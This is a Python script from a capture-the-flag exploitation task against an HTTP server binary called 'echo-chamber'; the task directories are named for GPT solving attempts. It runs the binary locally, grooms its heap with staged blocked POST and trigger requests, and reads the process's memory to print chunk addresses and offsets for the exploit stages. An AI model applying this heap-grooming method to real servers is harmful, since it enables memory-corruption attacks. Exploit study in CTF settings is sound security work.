#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p7 = load("p7", ROOT / "solve" / "attempt-gpt-07" / "partial_next_byte_dual_leak.py")
p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

HOST = b"Host: x\r\n"
B_MARK = b"BBBBMARK222YYYYYYYYYYY"


def u64(b: bytes) -> int:
    return int.from_bytes(b, "little")


def recv_until(sock: socket.socket, marker: bytes, limit: int = 0x20000) -> bytes:
    out = bytearray()
    while marker not in out and len(out) < limit:
        c = sock.recv(4096)
        if not c:
            break
        out += c
    return bytes(out)


def conn() -> socket.socket:
    s = socket.create_connection(("127.0.0.1", 9999), timeout=5)
    s.settimeout(5)
    return s


def prewarm() -> None:
    socks = []
    for i in range(p7.PRESPAWN_WORKERS):
        s = conn()
        s.sendall(f"GET /warm{i:02d} HTTP/1.1\r\n".encode() + HOST + f"Connection: keep-alive\r\nX: Y{i}\r\n\r\n".encode())
        r = recv_until(s, b"Try Harder.\n")
        if b"Try Harder.\n" not in r:
            raise RuntimeError("warm failed")
        socks.append(s)
    for s in socks:
        s.close()
    time.sleep(0.25)


def blocked_post(path: str, length: int, initial: bytes = b"") -> socket.socket:
    s = conn()
    s.sendall(f"POST {path} HTTP/1.1\r\n".encode() + HOST + f"Content-Length: {length}\r\n\r\n".encode() + initial)
    return s


def trigger() -> socket.socket:
    s = conn()
    s.sendall(b"GET /trigger HTTP/1.1\r\n" + HOST + b"A: AAAAMARK111XXXXXXXXXXX\r\nB: " + B_MARK + b"\r\n")
    return s


def main() -> int:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    with tempfile.TemporaryDirectory(prefix="echo-p7host-") as td:
        rd = Path(td)
        p7.copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p7.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p7.wait_for_server(proc)
            prewarm()
            source = blocked_post("/SRC23", -1, p7.SRC_MARKER); socks.append(source); time.sleep(0.03)
            for i in range(7): socks.append(blocked_post(f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
            victim = blocked_post("/VICTIM15", p7.VICTIM_LEN, b"V" * p7.VICTIM_PRIME); socks.append(victim); time.sleep(0.03)
            for i in range(7): socks.append(blocked_post(f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
            trig = trigger(); socks.append(trig); time.sleep(0.05)
            for i in range(15): socks.append(blocked_post(f"/GUARD{i}", 0x400, b"G")); time.sleep(0.005)
            time.sleep(0.5)

            maps = p5.parse_maps(proc.pid)
            try:
                hb = p9.heap_base(proc.pid)
            except RuntimeError:
                hb = 0x55555555A000
            frames = p5.readn_frames(proc.pid, p5.base_for(maps, "/chal"))
            srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
            victims = [f for f in frames if int(f["length"]) == p7.VICTIM_LEN]
            print(f"heap_base={hb:#x}")
            for f in srcs:
                print(f"S={int(f['data']):#x} S-heap={int(f['data']) - hb:#x}")
            for f in victims:
                print(f"P={int(f['data']):#x} P-heap={int(f['data']) - hb:#x}")
            if srcs and victims:
                saddr = int(srcs[0]["data"])
                paddr = int(victims[0]["data"])
                print(f"P-S={paddr - saddr:#x}")

            def q(addr: int) -> tuple[int, int]:
                b = p9.read_mem(proc.pid, addr, 0x10)
                return u64(b[:8]), u64(b[8:16])

            for h in p5.find_bytes(proc.pid, B_MARK):
                mp = p5.mapping_for(maps, h)
                if srcs and mp and mp.contains(int(srcs[0]["data"])):
                    bchunk = h - 0x22
                    print(f"B_marker={h:#x} B_chunk={bchunk:#x} B-P={bchunk - int(victims[0]['data']):#x}")
                    print(f"  B_hdr={q(bchunk)} B_user={q(bchunk + 0x10)}")
                    for off in (0x180, 0x1a0, 0x1c0, 0x1d0, 0x1e0, 0x200, 0x220, 0x240, 0x260, 0x280):
                        print(f"  P+{off:#x}: {q(int(victims[0]['data']) + off)}")
            return 0
        finally:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass
            if proc.poll() is None:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    pass


if __name__ == "__main__":
    raise SystemExit(main())
